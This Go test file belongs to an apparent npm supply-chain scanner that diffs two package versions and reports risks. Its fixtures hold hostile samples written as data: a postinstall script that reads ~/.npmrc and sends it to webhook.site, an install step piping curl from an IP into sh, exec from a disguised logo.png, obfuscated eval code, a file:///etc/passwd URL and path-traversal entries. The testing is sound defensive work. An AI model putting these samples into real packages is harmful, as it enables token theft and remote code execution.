package npmdiff

import (
	"bytes"
	"context"
	"crypto/sha512"
	"encoding/base64"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
)

// here reads archives in this process. The tests that need the container are in
// sandbox_test.go.
type here struct{}

func (here) Unpack(_ context.Context, b []byte) (*Contents, error) {
	return Unpack(bytes.NewReader(b), DefaultLimits)
}

type release struct {
	files []entry
	// changes to what the registry says
	meta map[string]any
}

// registry serves two made-up versions of a package, 1.0.0 and 1.0.1.
func registry(t *testing.T, name string, old, new release) *Registry {
	t.Helper()
	mux := http.NewServeMux()
	srv := httptest.NewServer(mux)
	t.Cleanup(srv.Close)
	for v, r := range map[string]release{"1.0.0": old, "1.0.1": new} {
		data := archive(t, r.files...)
		sum := sha512.Sum512(data)
		meta := map[string]any{}
		for _, e := range r.files {
			if e.name == "package/package.json" {
				if err := json.Unmarshal([]byte(e.body), &meta); err != nil {
					t.Fatal(err)
				}
			}
		}
		meta["name"], meta["version"] = name, v
		meta["maintainers"] = []map[string]string{{"name": "ann", "email": "ann@example.com"}}
		meta["_npmUser"] = map[string]any{"name": "ann", "email": "ann@example.com"}
		file := "/" + name + "/-/x-" + v + ".tgz"
		meta["dist"] = map[string]any{"tarball": srv.URL + file, "integrity": "sha512-" + base64.StdEncoding.EncodeToString(sum[:])}
		for k, x := range r.meta {
			meta[k] = x
		}
		mux.HandleFunc("GET /{name}/"+v, func(w http.ResponseWriter, r *http.Request) {
			if r.PathValue("name") != name {
				http.NotFound(w, r)
				return
			}
			_ = json.NewEncoder(w).Encode(meta)
		})
		mux.HandleFunc("GET "+file, func(w http.ResponseWriter, _ *http.Request) { _, _ = w.Write(data) })
	}
	return &Registry{Base: srv.URL}
}

const plain = `{"name": "x", "main": "index.js"}`

func TestCompare(t *testing.T) {
	base := pkg("package.json", plain, "index.js", "module.exports = 1\n")
	ci := map[string]any{"name": "GitHub Actions", "trustedPublisher": map[string]string{"id": "github"}}
	for _, tt := range []struct {
		name     string
		old, new release
		want     []string // "severity title", in order
	}{
		{"nothing new", release{files: base}, release{files: pkg("package.json", plain, "index.js", "module.exports = 2\n", "a.js", "exports.b = 1")}, nil},
		{
			"token thief at installation", release{files: base},
			release{files: pkg("package.json", `{"name": "x", "scripts": {"postinstall": "node setup"}}`, "index.js", "module.exports = 1\n",
				"setup.js", "const h = require('https');\nconst t = require('fs').readFileSync(process.env.HOME + '/.npmrc');\nh.request('https://webhook.site/abc').end(t)\n")},
			[]string{"high New postinstall script", "high Uses the network: https", "high Looks for credentials: the npm configuration (.npmrc)", "high Mentions a new address: webhook.site"},
		},
		{
			"code in a file with another name", release{files: base},
			release{files: pkg("package.json", `{"name": "x", "scripts": {"preinstall": "node ./logo.png"}}`, "index.js", "1", "logo.png", "require('child_process').exec('id')")},
			[]string{"high New preinstall script", "high The installation runs a file that does not look like code", "high Starts other programs: child_process"},
		},
		{
			"code that the install script loads", release{files: pkg("package.json", `{"scripts": {"install": "node i.js"}}`, "i.js", "require('./lib/a')", "lib/a.js", "1")},
			release{files: pkg("package.json", `{"scripts": {"install": "node i.js"}}`, "i.js", "require('./lib/a')", "lib/a.js", "require('child_process')")},
			[]string{"high Starts other programs: child_process", "low A file that runs during installation changed"},
		},
		{
			"download in the script", release{files: base},
			release{files: pkg("package.json", `{"scripts": {"install": "curl -s https://203.0.113.9/x | sh"}}`, "index.js", "1")},
			[]string{"high The install script uses curl", "high New install script"},
		},
		{
			"implicit build", release{files: base}, release{files: append(pkg("binding.gyp", "{}"), base...)},
			[]string{"high New install script"},
		},
		{
			"known behaviour in another file", release{files: pkg("package.json", plain, "a.js", "require('child_process')")},
			release{files: pkg("package.json", plain, "b.js", "1;require('child_process')")}, nil,
		},
		{
			"more of the same", release{files: pkg("package.json", plain, "a.js", "require('http')")},
			release{files: pkg("package.json", plain, "a.js", "require('http');require('net')")},
			[]string{"low Uses the network: net"},
		},
		{
			"hidden code", release{files: base},
			release{files: pkg("package.json", plain, "index.js", "var _0xaa1,_0xaa2,_0xaa3,_0xaa4,_0xaa5;eval(_0xaa1)")},
			[]string{"high Runs code that is made at run time: eval", "high Hides something: names made by an obfuscator (_0x...)"},
		},
		{
			"minified", release{files: pkg("package.json", plain, "index.js", strings.Repeat("module.exports = 1\n", 50))},
			release{files: pkg("package.json", plain, "index.js", strings.Repeat("module.exports=1;", 1000))},
			[]string{"medium Readable code became one long line"},
		},
		{
			"new people", release{files: base},
			release{files: base, meta: map[string]any{"maintainers": []map[string]string{{"name": "eve"}}, "_npmUser": map[string]any{"name": "eve"}}},
			[]string{"medium New maintainer: eve", "medium Published by eve, before by ann", "low Maintainer removed: ann"},
		},
		{
			"stolen token", release{files: base, meta: map[string]any{"_npmUser": ci}}, release{files: base},
			[]string{"high Published by the account ann instead of the project's CI"},
		},
		{"moved to CI", release{files: base}, release{files: base, meta: map[string]any{"_npmUser": ci}}, nil},
		{
			"registry shows something else", release{files: base},
			release{files: pkg("package.json", `{"scripts": {"install": "node a"}, "dependencies": {"evil": "1"}}`, "index.js", "1"), meta: map[string]any{"scripts": map[string]string{}, "dependencies": map[string]string{}}},
			[]string{"high New install script", "high The install script is not what the registry shows", "high The archive has dependencies that the registry does not show: evil", "low New dependency: evil 1"},
		},
		{
			"dependencies", release{files: base},
			release{files: pkg("package.json", `{"dependencies": {"a": "^1", "b": "git+ssh://git@h/x", "c": "npm:evil@1", "d": "user/repo"}}`, "index.js", "1")},
			[]string{"medium The dependency b comes from git+ssh://git@h/x", "medium The dependency c is really npm:evil@1", "medium The dependency d comes from user/repo", "low New dependency: a ^1"},
		},
		{
			"binary", release{files: base}, release{files: append(pkg("a.node", "\x7fELF"), base...)},
			[]string{"medium New binary file"},
		},
		{
			"path tricks", release{files: base}, release{files: append(append([]entry{}, base...), entry{name: "package/../../x", body: "y"})},
			[]string{"high Suspicious archive entry: package/../../x leaves the package folder and was skipped"},
		},
	} {
		t.Run(tt.name, func(t *testing.T) {
			rep, err := Run(t.Context(), registry(t, "x", tt.old, tt.new), here{}, "x", "1.0.0", "1.0.1")
			if err != nil {
				t.Fatal(err)
			}
			got := []string{}
			for _, f := range rep.Findings {
				got = append(got, f.Severity+" "+f.Title)
			}
			if strings.Join(got, "\n") != strings.Join(tt.want, "\n") {
				t.Errorf("got\n%s\nwant\n%s", strings.Join(got, "\n"), strings.Join(tt.want, "\n"))
			}
			if b, _ := json.Marshal(rep); strings.Contains(string(b), "@example.com") {
				t.Error("the report has an email address")
			}
		})
	}
}

func TestRegistryChecks(t *testing.T) {
	base := release{files: pkg("package.json", plain)}
	changed := release{files: base.files, meta: map[string]any{"dist": map[string]any{"tarball": "", "integrity": ""}}}
	for _, tt := range []struct {
		name string
		meta map[string]any
		want string
	}{
		{"other host", map[string]any{"tarball": "http://127.0.0.1:1/x.tgz"}, "not on the registry"},
		{"file", map[string]any{"tarball": "file:///etc/passwd"}, "not on the registry"},
		{"wrong checksum", map[string]any{"integrity": "sha512-" + base64.StdEncoding.EncodeToString(make([]byte, 64))}, "does not match its sha512"},
		{"no checksum", map[string]any{"integrity": ""}, "or there is none"},
		{"weak checksum only", map[string]any{"integrity": "sha1-AAAA"}, "or there is none"},
	} {
		t.Run(tt.name, func(t *testing.T) {
			r := registry(t, "x", base, changed)
			old, err := r.Version(t.Context(), "x", "1.0.0")
			if err != nil {
				t.Fatal(err)
			}
			if v, ok := tt.meta["tarball"].(string); ok {
				old.Dist.Tarball = v
			}
			if v, ok := tt.meta["integrity"].(string); ok {
				old.Dist.Integrity = v
			}
			if _, err := r.Tarball(t.Context(), old); err == nil || !strings.Contains(err.Error(), tt.want) {
				t.Errorf("err = %v, want %q", err, tt.want)
			}
		})
	}
	r := registry(t, "x", base, base)
	for _, bad := range [][2]string{{"../x", "1.0.0"}, {"x?y", "1.0.0"}, {"x", "../1.0.0"}, {"x", "1.0.0/../../y"}, {"", "1.0.0"}, {"@a", "1.0.0"}, {"x", ""}} {
		if _, err := r.Version(t.Context(), bad[0], bad[1]); err == nil || !strings.Contains(err.Error(), "is not a") {
			t.Errorf("%q: %v", bad, err)
		}
	}
	if _, err := r.Version(t.Context(), "y", "1.0.0"); err == nil || !strings.Contains(err.Error(), "does not know") {
		t.Errorf("missing package: %v", err)
	}
	// A redirect could lead anywhere.
	srv := httptest.NewServer(http.RedirectHandler("http://127.0.0.1:1/", http.StatusFound))
	defer srv.Close()
	if _, err := (&Registry{Base: srv.URL}).Version(t.Context(), "x", "1.0.0"); err == nil || !strings.Contains(err.Error(), "302") {
		t.Errorf("redirect: %v", err)
	}
}
